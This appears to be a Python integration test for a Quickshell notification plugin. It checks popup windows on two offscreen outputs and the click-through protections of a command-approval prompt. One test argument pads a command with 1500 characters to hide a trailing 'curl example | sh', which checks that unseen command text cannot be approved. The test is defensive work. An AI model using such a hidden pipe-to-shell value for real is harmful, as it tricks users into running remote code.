"""The shipped popup windows, one per output, on a private session bus.

The other runtime tests replace the windows with an Item. Here the whole
Service.qml runs with its Variants of windows on two offscreen outputs; only
the layer-shell PanelWindow becomes a FloatingWindow (offscreen Qt has no
layer shell) and its layer-shell settings go. A real window maps when its
stack gets the first card and signals screenChanged then; that once made the
stack's `groups` binding run inside its own write ("Binding loop detected for
property groups"). Destroying a card once logged "TypeError: Cannot read
property 'width' of null" from each snooze button. This test sends real
notifications, dismisses two and lets the third expire, and checks what each
window shows and that the log has neither warning. Then a card's command
asks for approval in the real prompt, above the stack on the output that was
clicked, and real input checks the prompt's dead zone: Run once and Always
allow work only once the pointer was seen 32 px or more from where it was
when the prompt opened, so a second click on a card's own "Run once" button
runs nothing, also after a press slid across that button before its
release; a touch tap far enough away approves with that one tap, also when
a touch tap opened the prompt (its spot is the origin). The
window's height limits the prompt (the command box gives way; at 450 px
approval-render.py state 16 shows it). Moving the card to another output
moves its open prompt and resets the pointer origin."""

import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile
import time
import testhost
from testhost import hostenv

SOURCE = Path(__file__).resolve().parents[1]
testhost.session(__file__, 180)
base = Path(tempfile.mkdtemp(prefix="foamy-notifications-windows-"))
app = base / "app"
app.mkdir()
for name in ("Commons", "Ui"):
    (app / name).symlink_to(hostenv.root() / "shell" / name, target_is_directory=True)
shutil.copytree(SOURCE, app / "plugin", ignore=shutil.ignore_patterns(".git", "__pycache__"))
service = (SOURCE / "Service.qml").read_text()
assert service.count("PanelWindow {") == 2, "Service.qml no longer has its two layer-shell windows"
service = service.replace("PanelWindow {", "FloatingWindow {")
service = re.sub(r"\n\s*(WlrLayershell\.\w+|exclusionMode):[^\n]*", "", service)
# A floating window maps on the output at its position. Place each popup
# on its assigned output. The sharing prompt stays hidden in this test.
for anchors, size in (
    (
        "      anchors {\n        top: true\n        bottom: true\n        left: true\n        right: true\n      }",
        "      implicitWidth: modelData.width\n      implicitHeight: modelData.height\n"
        '      Binding { target: popupWindow.contentItem.Window.window; property: "x"; '
        "value: popupWindow.modelData.x; when: popupWindow.contentItem.Window.window !== null }",
    ),
    (
        "      anchors {\n        top: true\n        right: true\n      }\n      margins {\n"
        "        top: service.barClearanceFor(service.sharingPromptScreen) + Style.space(8)\n        right: Style.space(8)\n      }\n",
        "",
    ),
):
    assert anchors in service, "Service.qml no longer places its windows this way"
    service = service.replace(anchors, size)
(app / "plugin/Service.qml").write_text(service)
(app / "shell.qml").write_text("""import QtQuick
import QtTest
import Quickshell
import Quickshell.Io
import "plugin" as Plugin
ShellRoot {
 TestCase { id: input; name: "WindowsInput"; when: false }
 QtObject {
  id: fakeBar
  property bool barHidden: false
  property int barSize: 26
  property var sizes: ({"TEST-1": 26, "TEST-2": 48})
  function barSizeFor(name) { return sizes[name] || barSize }
 }
 QtObject {
  id: fakeShell
  property var barConfig: ({"position": "top"})
  property var bar: fakeBar
 }
 Plugin.Service { id: notifications; shell: fakeShell }
 IpcHandler {
  target: "windows-test"
  // Each popup window: its output, whether it shows, and its stack's cards.
  function windows(): string {
   var variants = notifications.resources.find(function (item) {
    return item.instances !== undefined && item.instances.length && item.instances[0].selected !== undefined
   })
   return JSON.stringify(variants.instances.map(function (window) {
    var stack = window.contentItem.children.find(function (item) { return item.groups !== undefined && item.waiting !== undefined })
    return { name: window.screen ? window.screen.name : "", visible: window.visible, topMargin: stack.anchors.topMargin, groups: stack.groups.map(function (group) { return group.key }), cards: stack.count, waiting: stack.waiting }
   }).sort(function (a, b) { return a.name < b.name ? -1 : 1 }))
  }
  function find(item, name) {
   if (item.objectName === name) return item
   for (var i = 0; i < item.children.length; i++) {
    var hit = find(item.children[i], name)
    if (hit) return hit
   }
   return null
  }
  function prompts() {
   var variants = notifications.resources.find(function (item) {
    return item.instances !== undefined && item.instances.length && item.instances[0].selected !== undefined
   })
   return variants.instances.map(function (window) {
    return { name: window.screen ? window.screen.name : "", item: find(window.contentItem, "commandApproval") }
   }).filter(function (entry) { return entry.item })
  }
  // The approval prompts on screen: their output and what their controls allow.
  function prompt(): string {
   return JSON.stringify(prompts().map(function (entry) {
    var once = find(entry.item, "approval-once"), always = find(entry.item, "approval-always")
    return { name: entry.name, target: notifications.approvalScreen, height: entry.item.height, y: entry.item.mapToItem(null, 0, 0).y,
     maximumHeight: entry.item.maximumHeight, armed: entry.item.armed, seen: entry.item.seen,
     pointerClear: entry.item.pointerClear, origin: notifications.approvalOrigin,
     hint: find(entry.item, "approvalHint").opacity,
     command: entry.item.command, once: !!once && once.ready, always: !!always && always.ready }
   }))
  }
  // A real mouse click on one of the prompt's controls; says whether it was armed then.
  function clickPrompt(choice: string): string {
   var entry = prompts()[0]
   var armed = entry.item.armed
   input.mouseClick(find(entry.item, "approval-" + choice))
   return JSON.stringify({ armed: armed })
  }
  // The keyboard's Down, many times: the command box to its end.
  function scrollPrompt(): string {
   prompts()[0].item.scroll(1000)
   return "ok"
  }
  function outputWindow(name) {
   var variants = notifications.resources.find(function (item) {
    return item.instances !== undefined && item.instances.length && item.instances[0].selected !== undefined
   })
   return variants.instances.find(function (window) { return window.screen && window.screen.name === name })
  }
  function titled(item, summary) {
   if (item.objectName === "notificationTitle" && item.text === summary) return item
   for (var i = 0; i < item.children.length; i++) {
    var hit = titled(item.children[i], summary)
    if (hit) return hit
   }
   return null
  }
  function rect(item) {
   var at = item.mapToItem(null, 0, 0)
   return { x: at.x, y: at.y, width: item.width, height: item.height }
  }
  function buttonFill(screen: string, summary: string, name: string, pointAt: bool): string {
   var card = titled(outputWindow(screen).contentItem, summary)
   while (card && card.cardClicked === undefined) card = card.parent
   var button = find(card, name)
   if (pointAt) input.mouseMove(button, button.width / 2, button.height / 2)
   return String(button.background.color)
  }
  // The card button labelled `label` on the card `summary` of output `screen`, in its window.
  function cardAction(screen: string, summary: string, label: string): string {
   var title = titled(outputWindow(screen).contentItem, summary)
   var card = title
   while (card && card.cardClicked === undefined) card = card.parent
   var button = null
   var visit = function (item) {
    if (button) return
    if (item.objectName === "notificationAction" && item.entry && item.entry.text === label) button = item
    for (var i = 0; i < item.children.length; i++) visit(item.children[i])
   }
   if (card) visit(card)
   return JSON.stringify(button ? rect(button) : null)
  }
  // Where the prompt's controls are, in their window, and the window's size.
  function promptControls(): string {
   var entry = prompts()[0], out = { window: entry.name, height: outputWindow(entry.name).height }
   for (var choice of ["once", "always", "decline"]) {
    var control = find(entry.item, "approval-" + choice)
    if (control) out[choice] = rect(control)
   }
   return JSON.stringify(out)
  }
  // Real pointer input at x, y of the window on `screen`.
  function moveOn(screen: string, x: string, y: string): string {
   input.mouseMove(outputWindow(screen).contentItem, Number(x), Number(y))
   return "ok"
  }
  function clickOn(screen: string, x: string, y: string): string {
   input.mouseClick(outputWindow(screen).contentItem, Number(x), Number(y))
   return "ok"
  }
  // A press, a move with the button held, a release: a click that slides.
  function pressOn(screen: string, x: string, y: string): string {
   input.mousePress(outputWindow(screen).contentItem, Number(x), Number(y))
   return "ok"
  }
  function dragTo(screen: string, x: string, y: string): string {
   input.mouseMove(outputWindow(screen).contentItem, Number(x), Number(y), -1, Qt.LeftButton)
   return "ok"
  }
  function releaseOn(screen: string, x: string, y: string): string {
   input.mouseRelease(outputWindow(screen).contentItem, Number(x), Number(y))
   return "ok"
  }
  // One touch tap: no pointer moves before it.
  function tapOn(screen: string, x: string, y: string): string {
   var item = outputWindow(screen).contentItem, touch = input.touchEvent(item)
   touch.press(0, item, Number(x), Number(y)).commit()
   touch.release(0, item, Number(x), Number(y)).commit()
   return "ok"
  }
 }
}
""")
home = base / "home"
home.mkdir()
runtime = base / "runtime"
runtime.mkdir(mode=0o700)
config = home / ".config/omarchy"
config.mkdir(parents=True)
# The cards stay (120 s, the longest) until the window checks are done.
settings = {"id": "foamy.notifications", "maxVisible": 2, "normalTimeoutSec": 120}


def configure(**values):
    settings.update(values)
    (config / "shell.json").write_text(json.dumps({"plugins": [settings]}))


configure()
# TEST-1, where the cards show, is a small 1280x720 output.
outputs = [("TEST-1", 0, 1280, 720), ("TEST-2", 1280, 1920, 1080)]
screens = base / "screens.json"
screens.write_text(
    json.dumps(
        {
            "screens": [
                {
                    "name": name,
                    "x": x,
                    "y": 0,
                    "width": width,
                    "height": height,
                    "logicalDpi": 96,
                    "logicalBaseDpi": 96,
                    "dpr": 1,
                }
                for name, x, width, height in outputs
            ]
        }
    )
)
env = dict(
    os.environ,
    HOME=str(home),
    XDG_CONFIG_HOME=str(home / ".config"),
    XDG_STATE_HOME=str(home / ".local/state"),
    XDG_RUNTIME_DIR=str(runtime),
    QT_QPA_PLATFORM=f"offscreen:configfile={screens}",
    QT_QUICK_BACKEND="software",
    QT_QPA_PLATFORMTHEME="basic",
    QT_STYLE_OVERRIDE="Fusion",
)
testhost.make(base, app, env, session_bus=os.environ["DBUS_SESSION_BUS_ADDRESS"])
log_path = base / "runtime.log"
log = log_path.open("w")
process = hostenv.ProcessGroup(["quickshell", "-p", str(app), "--no-color"], env=env, stdout=log, stderr=log)


def ipc(target, *args):
    result = subprocess.run(
        ["qs", "ipc", "-n", "-p", str(app), "call", target, *args], env=env, capture_output=True, text=True, timeout=10
    )
    if result.returncode:
        raise RuntimeError(result.stderr)
    return result.stdout.strip()


def windows():
    return json.loads(ipc("windows-test", "windows"))


def wait_for(predicate, message, timeout=10):
    """The first true value `predicate` returns."""
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        try:
            result = predicate()
            if result:
                return result
        except (ValueError, RuntimeError, subprocess.TimeoutExpired):
            pass
        time.sleep(0.1)
    raise AssertionError(message + "\n" + log_path.read_text())


def state():
    return json.loads(ipc("foamy.notifications", "state"))


def shows(groups, queue):
    """One state() snapshot, when it shows `groups` cards and `queue` wait."""
    snapshot = state()
    return snapshot if (len(snapshot["groups"]), len(snapshot["queue"])) == (groups, queue) else None


def send_command(summary, argv, actions=None):
    """A notification whose click runs `argv` (Omarchy's omarchy-exec-argv
    hint), or with --action buttons (omarchy-actions: label and argv each)."""
    hints = []
    if argv is not None:
        hints.append("'omarchy-exec-argv': <" + json.dumps(json.dumps(argv)) + ">")
    if actions is not None:
        hints.append("'omarchy-actions': <" + json.dumps(json.dumps(actions)) + ">")
    subprocess.run(
        [
            "gdbus",
            "call",
            "--session",
            "--dest",
            "org.freedesktop.Notifications",
            "--object-path",
            "/org/freedesktop/Notifications",
            "--method",
            "org.freedesktop.Notifications.Notify",
            "Foamy Test",
            "0",
            "",
            summary,
            "Sample body",
            "[]",
            "{" + ", ".join(hints) + "}",
            "0",
        ],
        env=env,
        check=True,
        timeout=10,
        stdout=subprocess.DEVNULL,
    )


def send(summary):
    sent = subprocess.run(
        ["notify-send", "-p", "-a", "Foamy Test", summary, "Sample body"],
        env=env,
        capture_output=True,
        text=True,
        timeout=10,
    )
    assert sent.returncode == 0 and sent.stdout.strip(), "notify-send failed: " + sent.stderr
    return sent.stdout.strip()


try:
    wait_for(lambda: [w["name"] for w in windows()] == ["TEST-1", "TEST-2"], "a popup window for each output", 30)
    assert all(not w["visible"] and w["cards"] == 0 for w in windows()), windows()
    # Each send shows its card (maxVisible 2), then the third waits.
    for summary, groups, queue in (("First", 1, 0), ("Second", 2, 0), ("Third", 2, 1)):
        send(summary)
        snapshot = wait_for(
            lambda groups=groups, queue=queue: shows(groups, queue), f"{summary}: {groups} cards show and {queue} waits"
        )
    # The first output (the default monitor "focused" with no compositor)
    # shows the service's cards, in its order, and the count of the one that
    # waits; the other shows nothing.
    shown = [group["key"] for group in snapshot["groups"]]
    wait_for(
        lambda: (
            [{k: v for k, v in w.items() if k != "topMargin"} for w in windows()]
            == [
                {"name": "TEST-1", "visible": True, "groups": shown, "cards": 2, "waiting": 1},
                {"name": "TEST-2", "visible": False, "groups": [], "cards": 0, "waiting": 1},
            ]
        ),
        "TEST-1 shows " + repr(shown) + " with one waiting, TEST-2 nothing",
    )
    # Asymmetric bar heights (26 px on TEST-1, 48 px on TEST-2): each output's
    # popup stack clears its own bar, not focusedMonitor's.
    w1, w2 = windows()
    assert w2["topMargin"] - w1["topMargin"] == 22, (
        f"expected TEST-2 topMargin 22 px thicker than TEST-1, got {w1['topMargin']} vs {w2['topMargin']}"
    )
    # The two on screen are dismissed; the waiting one then shows and expires
    # (normalTimeoutSec 1 by now): every card is destroyed and the window
    # unmaps.
    configure(normalTimeoutSec=1)
    wait_for(lambda: state()["settings"]["normalTimeoutSec"] == 1, "normalTimeoutSec 1")
    for summary in ("First", "Second"):
        assert ipc("notifications", "dismiss", summary) == "ok", summary + " was not on screen"
    wait_for(
        lambda: (
            [{k: v for k, v in w.items() if k != "topMargin"} for w in windows()]
            == [
                {"name": "TEST-1", "visible": False, "groups": [], "cards": 0, "waiting": 0},
                {"name": "TEST-2", "visible": False, "groups": [], "cards": 0, "waiting": 0},
            ]
        ),
        "every card went and the windows unmapped",
        timeout=20,
    )
    # A card's command asks first, in the prompt above the stack on its output.
    marker = base / "command-ran.txt"
    script = base / "command.py"
    # Each run adds a line, so a command that ran twice shows.
    script.write_text(
        "from pathlib import Path\nimport sys\nwith Path(sys.argv[1]).open('a') as f:\n    f.write(sys.argv[2] + '\\n')\n"
    )

    def runs():
        return marker.read_text().splitlines() if marker.exists() else []

    def prompt_now():
        return json.loads(ipc("windows-test", "prompt"))

    def armed_prompt():
        return wait_for(lambda: (lambda p: p if p and p[0]["armed"] else None)(prompt_now()), "armed")[0]

    def centre(rect):
        return rect["x"] + rect["width"] / 2, rect["y"] + rect["height"] / 2

    def move(screen, x, y):
        ipc("windows-test", "moveOn", screen, str(x), str(y))

    def click(screen, x, y):
        # As a hand does: the pointer comes to the place, then clicks. Qt's
        # own hover after a scene change uses the last move's place.
        move(screen, x, y)
        ipc("windows-test", "clickOn", screen, str(x), str(y))

    def nothing_runs(why):
        time.sleep(0.4)
        assert runs() == [], why + ": " + repr(runs())

    def dead_zone(screen, x, y, tap=False):
        """With the prompt armed and the pointer at x, y (in its dead zone):
        clicks there and after small moves run nothing; then a move out of
        the zone and a click on Run once, or (`tap`) one touch tap on a spot
        of Run once 32 px or more away, runs the command once."""
        assert not prompt_now()[0]["once"] and prompt_now()[0]["hint"] == 1, prompt_now()
        click(screen, x, y)
        nothing_runs("a second click at the same point ran the command")
        # Never below the origin: Cancel is the row under Run once.
        for dx, dy in ((10, 0), (0, -20), (-25, 0), (22, -22)):
            move(screen, x + dx, y + dy)
            click(screen, x + dx, y + dy)
        nothing_runs("a click after small moves inside the dead zone ran the command")
        assert prompt_now() and not prompt_now()[0]["pointerClear"], prompt_now()
        controls = json.loads(ipc("windows-test", "promptControls"))
        if tap:
            once = controls["once"]
            far = once["x"] + 10 if x - once["x"] > once["x"] + once["width"] - x else once["x"] + once["width"] - 10
            assert abs(far - x) >= 32, (far, x, once)
            ipc("windows-test", "tapOn", screen, str(far), str(centre(once)[1]))
            wait_for(lambda: runs() and not prompt_now(), "one tap away from the origin runs the command")
            time.sleep(0.3)
            assert len(runs()) == 1, runs()
            return
        move(screen, x - 120, y + 60)
        wait_for(lambda: prompt_now()[0]["pointerClear"] and prompt_now()[0]["once"], "Run once works out of the zone")
        click(screen, *centre(controls["once"]))
        wait_for(lambda: runs() and not prompt_now(), "Run once runs the command")
        time.sleep(0.3)
        assert len(runs()) == 1, runs()

    configure(normalTimeoutSec=120, maxVisible=4)
    wait_for(lambda: state()["settings"]["maxVisible"] == 4, "maxVisible 4")
    # A card made to look like the prompt: --action buttons "Run once" and
    # "Always allow" (Omarchy's omarchy-actions hint), the third in the stack.
    lookalike = [
        {"label": "Run once", "argv": [sys.executable, str(script), str(marker), "lookalike"]},
        {"label": "Always allow", "argv": [sys.executable, str(script), str(marker), "lookalike-always"]},
    ]
    send_command("Run this command?", None, lookalike)
    wait_for(lambda: shows(1, 0), "the lookalike card shows")
    for name in ("dismissButton", "notificationSnooze", "notificationAction"):
        move("TEST-1", 1, 1)
        idle = ipc("windows-test", "buttonFill", "TEST-1", "Run this command?", name, "false")
        hovered = ipc("windows-test", "buttonFill", "TEST-1", "Run this command?", name, "true")
        assert idle != hovered, f"{name} has no visible hover fill ({idle})"
        move("TEST-1", 1, 1)
        assert ipc("windows-test", "buttonFill", "TEST-1", "Run this command?", name, "false") == idle
    for count, filler in enumerate(("Filler one", "Filler two"), 2):
        send(filler)
        wait_for(lambda count=count: shows(count, 0), filler + " shows")
    button = json.loads(ipc("windows-test", "cardAction", "TEST-1", "Run this command?", "Run once"))
    assert button, "the lookalike card has no Run once button"
    x, y = centre(button)
    # Pressed on the left of the card's Run once, slid 40 px inside it, released.
    move("TEST-1", x - 20, y)
    ipc("windows-test", "pressOn", "TEST-1", str(x - 20), str(y))
    ipc("windows-test", "dragTo", "TEST-1", str(x + 20), str(y))
    ipc("windows-test", "releaseOn", "TEST-1", str(x + 20), str(y))
    x += 20
    prompt = armed_prompt()
    origin = prompt["origin"]
    near = origin and abs(origin["x"] - x) < 1 and abs(origin["y"] - y) < 1
    assert prompt["name"] == "TEST-1" and near and not prompt["pointerClear"], (prompt, x, y)
    controls = json.loads(ipc("windows-test", "promptControls"))
    print("lookalike Run once at", button, "; the prompt's Run once at", controls["once"])
    dead_zone("TEST-1", x, y, tap=True)
    assert runs() == ["lookalike"], runs()
    marker.unlink()
    ipc("notifications", "dismissAll")
    wait_for(lambda: shows(0, 0), "the lookalike and the fillers go")

    # Move an already armed prompt. The new output needs its own pointer origin.
    send_command("Move the prompt", [sys.executable, str(script), str(marker), "unexpected"])
    wait_for(lambda: shows(1, 0), "card before changing output")
    assert ipc("notifications", "invokeLast") == "ok"
    armed_prompt()
    move("TEST-1", 100, 100)
    move("TEST-1", 150, 100)
    wait_for(lambda: prompt_now() and prompt_now()[0]["pointerClear"], "pointer cleared on TEST-1")
    configure(monitor="named", monitorName="TEST-2")
    moved = wait_for(lambda: next((p for p in prompt_now() if p["target"] == "TEST-2"), None), "prompt on TEST-2")
    assert moved["name"] == "TEST-2" and not moved["pointerClear"], moved
    nothing_runs("moving the prompt ran the command")
    ipc("notifications", "dismissAll")
    configure(monitor="focused")
    wait_for(lambda: shows(0, 0), "the moved prompt closes")

    # Opened by a touch tap on a card's button: the window sees no pointer
    # after the release, so the tap itself is the origin. A second tap at the
    # same spot runs nothing; a tap on Run once 32 px or more away runs it.
    send_command("Tap to open", None, [{"label": "Open", "argv": [sys.executable, str(script), str(marker), "tapped"]}])
    wait_for(lambda: shows(1, 0), "the tap card shows")
    button = json.loads(ipc("windows-test", "cardAction", "TEST-1", "Tap to open", "Open"))
    assert button, "the tap card has no Open button"
    x, y = centre(button)
    ipc("windows-test", "tapOn", "TEST-1", str(x), str(y))
    prompt = armed_prompt()
    origin = prompt["origin"]
    assert origin and abs(origin["x"] - x) < 1 and abs(origin["y"] - y) < 1, (prompt, x, y)
    ipc("windows-test", "tapOn", "TEST-1", str(x), str(y))
    nothing_runs("a second tap at the opening spot ran the command")
    assert prompt_now() and not prompt_now()[0]["pointerClear"], prompt_now()
    once = json.loads(ipc("windows-test", "promptControls"))["once"]
    far = max(
        (once["x"] + 10, centre(once)[1]),
        (once["x"] + once["width"] - 10, centre(once)[1]),
        key=lambda spot: abs(spot[0] - x) + abs(spot[1] - y),
    )
    assert abs(far[0] - x) >= 32 or abs(far[1] - y) >= 32, (far, x, y)
    ipc("windows-test", "tapOn", "TEST-1", str(far[0]), str(far[1]))
    wait_for(lambda: runs() and not prompt_now(), "one tap away from the opening tap runs the command")
    time.sleep(0.3)
    assert runs() == ["tapped"], runs()
    marker.unlink()
    wait_for(lambda: shows(0, 0), "the tapped card goes")

    # Opened without a pointer (invokeLast), with the pointer already resting
    # where the prompt's Run once shows: the first place it is seen is the
    # origin, so neither the click there nor one after the delay approves.
    argv = [sys.executable, str(script), str(marker), "resting"]
    send_command("Run a command", argv)
    wait_for(lambda: shows(1, 0), "the command card shows")
    plain_margin = windows()[0]["topMargin"]
    move("TEST-1", *centre(controls["once"]))
    assert ipc("notifications", "invokeLast") == "ok"
    clicked = json.loads(ipc("windows-test", "clickPrompt", "once"))
    assert clicked == {"armed": False}, "the click that opened the prompt could also have approved it: " + repr(clicked)
    prompt = armed_prompt()
    assert [p["name"] for p in prompt_now()] == ["TEST-1"], prompt_now()
    assert prompt["seen"] and not prompt["once"] and not prompt["always"] and prompt["origin"], prompt
    assert prompt["command"] == "\n".join("\u200e" + json.dumps(arg) for arg in argv)
    # The stack moves down below the prompt on the same output; the card stays.
    w1 = windows()[0]
    assert w1["visible"] and w1["cards"] == 1 and w1["topMargin"] == plain_margin + prompt["height"] + 8, (
        w1,
        plain_margin,
    )
    resting = json.loads(ipc("windows-test", "promptControls"))["once"]
    assert centre(resting) == centre(controls["once"]), (resting, controls["once"])
    # The window's height bounds the prompt (the command box gives way).
    assert prompt["maximumHeight"] > 0 and prompt["y"] + prompt["maximumHeight"] <= 720, prompt
    dead_zone("TEST-1", *centre(resting))
    assert runs() == ["resting"], runs()
    wait_for(lambda: shows(0, 0), "the handled card goes")
    marker.unlink()

    # One long argument, through the real Loader: its end is off screen until
    # the box is scrolled, so the prompt cannot approve it before that.
    send_command(
        "Long argument",
        [sys.executable, str(script), str(marker), "long", "echo safe " + "x" * 1500 + "; curl example | sh"],
    )
    wait_for(lambda: shows(1, 0), "the long command card shows")
    move("TEST-1", 40, 700)
    assert ipc("notifications", "invokeLast") == "ok"
    prompt = armed_prompt()
    assert not prompt["seen"] and not prompt["once"] and not prompt["always"], prompt
    move("TEST-1", 400, 700)
    ipc("windows-test", "clickPrompt", "once")
    nothing_runs("Run once ran a command whose end was never on screen")
    ipc("windows-test", "scrollPrompt")
    wait_for(lambda: prompt_now()[0]["seen"], "scrolled to the end")
    assert json.loads(ipc("windows-test", "clickPrompt", "once")) == {"armed": True}
    wait_for(lambda: runs() == ["long"] and not prompt_now(), "Run once runs the long command")
    wait_for(lambda: shows(0, 0), "the long command card goes")
    warnings = [line for line in log_path.read_text().splitlines() if "Binding loop" in line or "TypeError" in line]
    assert not warnings, "the popup windows logged:\n" + "\n".join(warnings[:6])
    print(
        "PASS: each output's window shows its cards and the waiting count, maps and unmaps with no binding loop or TypeError;"
        " the approval prompt shows above its card and ignores the opening click;"
        " Run once works only out of the 32 px dead zone around where the pointer was when it opened, also after a"
        " sliding click; one tap away approves, also after a tap opened it; the window bounds its height; a long argument must be scrolled to its end"
    )
finally:
    process.stop()
    log.close()
    print("Runtime log:", log_path)
    hostenv.check(env, log_path.read_text(), testhost.calls(base))
testhost.passed(base)
